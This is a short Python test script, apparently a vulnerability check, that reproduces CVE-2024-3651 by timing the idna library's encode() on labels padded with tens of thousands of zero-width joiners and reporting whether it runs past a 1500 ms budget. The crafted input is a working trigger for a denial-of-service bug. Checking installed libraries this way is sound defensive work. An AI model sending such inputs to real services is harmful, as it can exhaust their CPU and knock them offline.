# CVE-2024-3651: quadratic time in idna.encode() on labels with many joiners.
import json, os, sys, time

root = os.environ["ATHAR_TARGET"]
sys.path.insert(0, root)
sys.path.insert(0, os.path.join(root, "src"))
import idna  # noqa: E402

BUDGET = 1500
worst, at, triggered = 0, 0, False
for n in (1000, 5000, 20000, 60000):
    s = "a" + "\u200c" * n + "a"
    t0 = time.time()
    try:
        idna.encode(s)
    except Exception:
        pass
    dt = int((time.time() - t0) * 1000)
    if dt > worst:
        worst, at = dt, n
    if dt > BUDGET:
        triggered = True
        break

print(json.dumps({
    "triggered": triggered,
    "detail": (f"encode() took {worst} ms on {at} joiners (quadratic)"
               if triggered else f"encode() stayed under {BUDGET} ms up to 60000 joiners (worst {worst} ms)"),
    "metrics": {"worst_ms": worst, "joiners": at},
}))
